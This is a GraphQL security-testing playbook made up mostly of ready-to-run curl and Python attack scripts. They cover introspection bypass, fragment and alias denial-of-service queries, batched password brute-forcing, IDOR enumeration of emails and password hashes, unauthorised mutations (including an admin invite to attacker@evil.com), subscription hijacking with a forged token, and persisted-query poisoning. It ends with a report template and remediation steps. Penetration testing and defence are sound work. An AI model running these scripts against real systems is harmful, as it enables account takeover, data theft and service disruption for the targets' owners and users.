# GraphQL Infrastructure Security — Introspection, Query Abuse, Authorization Bypass

Comprehensive security testing methodology for GraphQL APIs covering introspection leaks, query complexity abuse, batching attacks, field-level authorization flaws, subscription hijacking, and persisted query manipulation.

## Overview

GraphQL provides a flexible query language for APIs but introduces unique attack surfaces not found in traditional REST architectures. Misconfigured GraphQL endpoints can expose the entire schema, allow denial-of-service through deeply nested queries, leak data through improper field-level authorization, and enable batch operations that bypass rate limiting. This playbook provides systematic testing phases for each attack vector.

## Prerequisites

- Kali Linux or equivalent pentest distribution
- Tools: `curl`, `nmap`, `nuclei`, `graphw00f`, `InQL` (Burp extension), `graphql-cop`, `clairvoyance`
- Python 3 with `requests` and `websockets` libraries
- Network access to the target GraphQL endpoint
- Output directory prepared:

```bash
TARGET="target.com"
GQL_ENDPOINT="https://$TARGET/graphql"
mkdir -p /workspace/output/TARGET_graphql_security
OUTDIR="/workspace/output/TARGET_graphql_security"

# Install GraphQL-specific tools
pip3 install graphql-cop clairvoyance 2>/dev/null
```

---

## Phase 1: Endpoint Discovery and Introspection Check

```bash
# Discover GraphQL endpoints — common paths
GQL_PATHS=(
  "/graphql" "/graphiql" "/gql" "/query" "/api/graphql"
  "/api/gql" "/v1/graphql" "/v2/graphql" "/graphql/console"
  "/playground" "/explorer" "/altair" "/api/graphiql"
  "/graphql/v1" "/graphql/schema" "/__graphql"
)

for path in "${GQL_PATHS[@]}"; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://$TARGET$path" \
    -H "Content-Type: application/json" \
    -d '{"query":"{__typename}"}')
  if [ "$RESP" = "200" ] || [ "$RESP" = "400" ]; then
    echo "[FOUND] GraphQL endpoint at $path (HTTP $RESP)" | tee -a "$OUTDIR/endpoints.txt"
  fi
done

# Full introspection query
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { queryType { name } mutationType { name } subscriptionType { name } types { name kind fields { name type { name kind ofType { name kind } } } } } }"}' \
  | python3 -m json.tool > "$OUTDIR/introspection_full.json"

# Check if introspection is enabled
INTRO_CHECK=$(curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { types { name } } }"}')
if echo "$INTRO_CHECK" | grep -q "__schema"; then
  echo "[VULN] Introspection is ENABLED" | tee -a "$OUTDIR/findings.txt"
else
  echo "[INFO] Introspection appears disabled — attempting bypass"
  # Try GET method introspection
  curl -s "$GQL_ENDPOINT?query=%7B__schema%7Btypes%7Bname%7D%7D%7D" \
    > "$OUTDIR/introspection_get.json"
  # Try with different content types
  curl -s -X POST "$GQL_ENDPOINT" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d 'query={__schema{types{name}}}' > "$OUTDIR/introspection_form.json"
fi

# Fingerprint GraphQL engine
graphw00f -t "$GQL_ENDPOINT" 2>/dev/null | tee "$OUTDIR/engine_fingerprint.txt"

# Extract types and fields from introspection
cat "$OUTDIR/introspection_full.json" | \
  python3 -c "
import json,sys
data=json.load(sys.stdin)
for t in data.get('data',{}).get('__schema',{}).get('types',[]):
    if not t['name'].startswith('__'):
        fields = [f['name'] for f in (t.get('fields') or [])]
        print(f\"{t['name']}: {', '.join(fields)}\")
" > "$OUTDIR/schema_types.txt"
```

---

## Phase 2: Query Complexity and Depth Analysis

```bash
# Test for query depth limits — nested relay-style queries
# Build deeply nested query (10 levels)
DEEP_QUERY='{"query":"{ users { friends { friends { friends { friends { friends { friends { friends { friends { friends { id name } } } } } } } } } } }"}'
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d "$DEEP_QUERY" | tee "$OUTDIR/depth_test.json"

# Test query complexity (wide query with many fields)
WIDE_QUERY='{"query":"{ users { id name email phone address role createdAt updatedAt lastLogin status preferences { theme language timezone notifications { email sms push } } } }"}'
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d "$WIDE_QUERY" | tee "$OUTDIR/width_test.json"

# Circular fragment DoS (resource exhaustion)
FRAGMENT_BOMB='{"query":"query { users { ...F1 } } fragment F1 on User { friends { ...F2 } } fragment F2 on User { friends { ...F1 } }"}'
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d "$FRAGMENT_BOMB" | tee "$OUTDIR/fragment_dos.json"

# Alias-based DoS — same field queried many times under different aliases
ALIAS_QUERY='{"query":"{ a1:users{id} a2:users{id} a3:users{id} a4:users{id} a5:users{id} a6:users{id} a7:users{id} a8:users{id} a9:users{id} a10:users{id} a11:users{id} a12:users{id} a13:users{id} a14:users{id} a15:users{id} a16:users{id} a17:users{id} a18:users{id} a19:users{id} a20:users{id} }"}'
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d "$ALIAS_QUERY" | tee "$OUTDIR/alias_dos.json"

# Measure response times to gauge cost
for i in 5 10 15 20; do
  ALIASES=$(python3 -c "print(' '.join([f'a{j}:users{{id}}' for j in range($i)]))")
  TIME=$(curl -s -o /dev/null -w "%{time_total}" -X POST "$GQL_ENDPOINT" \
    -H "Content-Type: application/json" \
    -d "{\"query\":\"{ $ALIASES }\"}")
  echo "Aliases=$i Time=${TIME}s" | tee -a "$OUTDIR/complexity_timing.txt"
done
```

---

## Phase 3: Batching Abuse

```bash
# Array-based query batching — bypass rate limits
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d '[
    {"query":"{ user(id:1) { email passwordHash } }"},
    {"query":"{ user(id:2) { email passwordHash } }"},
    {"query":"{ user(id:3) { email passwordHash } }"},
    {"query":"{ user(id:4) { email passwordHash } }"},
    {"query":"{ user(id:5) { email passwordHash } }"}
  ]' | tee "$OUTDIR/batch_test.json"

# Batched brute-force login — single request, many attempts
python3 -c "
import json
queries = []
passwords = ['password','123456','admin','letmein','welcome','monkey','dragon']
for i, pw in enumerate(passwords):
    queries.append({
        'query': 'mutation { login(email:\"admin@target.com\", password:\"' + pw + '\") { token } }',
        'operationName': None
    })
print(json.dumps(queries))
" | curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d @- | tee "$OUTDIR/batch_bruteforce.json"

# Batched IDOR enumeration — extract many user profiles in one request
python3 -c "
import json
queries = [{'query': f'{{ user(id:{i}) {{ id name email role }} }}'} for i in range(1,51)]
print(json.dumps(queries))
" | curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d @- | python3 -m json.tool > "$OUTDIR/batch_idor.json"

# Check if batching is limited
python3 -c "
import json
queries = [{'query': '{__typename}'} for _ in range(100)]
print(json.dumps(queries))
" | curl -s -o /dev/null -w "%{http_code}" -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d @- | tee "$OUTDIR/batch_limit_check.txt"
```

---

## Phase 4: Field-Level Authorization Testing

```bash
# Access sensitive fields on User type without authentication
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ users { id email role isAdmin passwordHash ssn creditCard } }"}' \
  | tee "$OUTDIR/field_authz_noauth.json"

# Access admin-only fields with regular user token
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $USER_TOKEN" \
  -d '{"query":"{ users { id email role isAdmin internalNotes auditLog { action timestamp } } }"}' \
  | tee "$OUTDIR/field_authz_user.json"

# Horizontal privilege escalation — access other users' private data
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $USER_TOKEN" \
  -d '{"query":"{ user(id:1) { id email personalData { ssn address phone } } }"}' \
  | tee "$OUTDIR/field_authz_hpe.json"

# Test mutations without proper authorization
MUTATIONS=(
  '{"query":"mutation { deleteUser(id:1) { success } }"}'
  '{"query":"mutation { updateRole(userId:1, role:\"ADMIN\") { id role } }"}'
  '{"query":"mutation { createInvite(email:\"attacker@evil.com\", role:\"ADMIN\") { code } }"}'
)
for mut in "${MUTATIONS[@]}"; do
  curl -s -X POST "$GQL_ENDPOINT" \
    -H "Content-Type: application/json" \
    -d "$mut" | tee -a "$OUTDIR/mutation_authz.json"
  echo "---" >> "$OUTDIR/mutation_authz.json"
done

# Test __type introspection on sensitive types even when full introspection is off
for typename in User Admin Secret InternalConfig Payment; do
  curl -s -X POST "$GQL_ENDPOINT" \
    -H "Content-Type: application/json" \
    -d "{\"query\":\"{ __type(name:\\\"$typename\\\") { fields { name type { name } } } }\"}" \
    | tee -a "$OUTDIR/type_probe.json"
done
```

---

## Phase 5: Subscription Hijacking

```bash
# Test WebSocket-based GraphQL subscriptions
# Subscriptions typically use ws:// or wss:// on the same endpoint
python3 << 'PYEOF'
import asyncio, websockets, json

async def test_subscription():
    uri = "wss://TARGET_REPLACE/graphql"
    try:
        async with websockets.connect(uri, subprotocols=["graphql-ws"]) as ws:
            # Initialize connection
            await ws.send(json.dumps({"type": "connection_init", "payload": {}}))
            resp = await asyncio.wait_for(ws.recv(), timeout=5)
            print(f"Init response: {resp}")

            # Subscribe to all user events without auth
            await ws.send(json.dumps({
                "id": "1",
                "type": "start",
                "payload": {
                    "query": "subscription { userEvents { userId action data } }"
                }
            }))

            # Listen for events
            for _ in range(10):
                try:
                    msg = await asyncio.wait_for(ws.recv(), timeout=10)
                    print(f"Event: {msg}")
                except asyncio.TimeoutError:
                    break
    except Exception as e:
        print(f"Error: {e}")

asyncio.run(test_subscription())
PYEOF

# Test subscription with forged user context
python3 << 'PYEOF'
import asyncio, websockets, json

async def hijack_subscription():
    uri = "wss://TARGET_REPLACE/graphql"
    async with websockets.connect(uri, subprotocols=["graphql-ws"]) as ws:
        # Send init with stolen/forged auth
        await ws.send(json.dumps({
            "type": "connection_init",
            "payload": {"Authorization": "Bearer FORGED_TOKEN"}
        }))
        resp = await asyncio.wait_for(ws.recv(), timeout=5)
        print(f"Auth response: {resp}")

        # Subscribe to admin notifications
        await ws.send(json.dumps({
            "id": "1",
            "type": "start",
            "payload": {
                "query": "subscription { adminNotifications { message severity data } }"
            }
        }))
        msg = await asyncio.wait_for(ws.recv(), timeout=10)
        print(f"Subscription result: {msg}")

asyncio.run(hijack_subscription())
PYEOF
```

---

## Phase 6: Persisted Query Manipulation

```bash
# Test Automatic Persisted Queries (APQ) — send hash without query
# If the server uses APQ, it accepts sha256 hashes instead of full queries
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d '{
    "extensions": {
      "persistedQuery": {
        "version": 1,
        "sha256Hash": "ecf4edb46db40b5132295c0291d62fb65d6759a9eedfa4d5d612dd5ec54a6b38"
      }
    }
  }' | tee "$OUTDIR/apq_test.json"

# Register a malicious query via APQ
MALICIOUS_QUERY='{ users { id email passwordHash } }'
HASH=$(echo -n "$MALICIOUS_QUERY" | sha256sum | awk '{print $1}')
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d "{
    \"query\": \"$MALICIOUS_QUERY\",
    \"extensions\": {
      \"persistedQuery\": {
        \"version\": 1,
        \"sha256Hash\": \"$HASH\"
      }
    }
  }" | tee "$OUTDIR/apq_register.json"

# Replay registered malicious query using only the hash
curl -s -X POST "$GQL_ENDPOINT" \
  -H "Content-Type: application/json" \
  -d "{
    \"extensions\": {
      \"persistedQuery\": {
        \"version\": 1,
        \"sha256Hash\": \"$HASH\"
      }
    }
  }" | tee "$OUTDIR/apq_replay.json"

# Enumerate known persisted query hashes via brute force
# Common queries often have predictable hashes
for query in '{__typename}' '{users{id}}' '{me{id email}}' '{viewer{id}}'; do
  H=$(echo -n "$query" | sha256sum | awk '{print $1}')
  RESP=$(curl -s -X POST "$GQL_ENDPOINT" \
    -H "Content-Type: application/json" \
    -d "{\"extensions\":{\"persistedQuery\":{\"version\":1,\"sha256Hash\":\"$H\"}}}")
  echo "Query: $query Hash: $H" | tee -a "$OUTDIR/apq_enum.txt"
  echo "Response: $RESP" | tee -a "$OUTDIR/apq_enum.txt"
done

# Run graphql-cop for automated checks
graphql-cop -t "$GQL_ENDPOINT" 2>/dev/null | tee "$OUTDIR/graphql_cop.txt"
```

---

## Report Template

```
## GraphQL Security Assessment — $TARGET

### Executive Summary
[Summary of GraphQL attack surface, critical data exposure risks, and DoS vectors]

### Findings

| # | Finding                            | Severity | Evidence File            |
|---|------------------------------------|----------|--------------------------|
| 1 | Introspection enabled              | Medium   | introspection_full.json  |
| 2 | No query depth limit               | High     | depth_test.json          |
| 3 | Batching allows brute force        | High     | batch_bruteforce.json    |
| 4 | Sensitive fields exposed (no auth) | Critical | field_authz_noauth.json  |
| 5 | Subscription hijacking possible    | High     | (subscription output)    |
| 6 | APQ allows malicious query persist | Medium   | apq_register.json       |

### Remediation
1. Disable introspection in production: set `introspection: false`
2. Implement query depth (max 7-10) and complexity limits
3. Disable or limit query batching; enforce per-operation rate limits
4. Apply field-level authorization resolvers on every sensitive field
5. Authenticate WebSocket connections and validate subscription permissions
6. Use an allowlist for persisted queries; disable APQ registration in production
7. Implement query cost analysis to reject expensive operations
```

## Pro Tips

1. **Introspection disabled?** Use `clairvoyance` to reconstruct schemas via field suggestion errors
2. **Batching** is the #1 GraphQL rate-limit bypass — a single HTTP request can contain hundreds of operations
3. **Alias amplification** can multiply server-side work 100x within a single query
4. **Field suggestions** in error messages reveal schema even without introspection enabled
5. **Subscriptions** are often less protected than queries/mutations since they use a separate WebSocket auth flow
6. **APQ** without allowlists lets attackers permanently register any query in the server cache
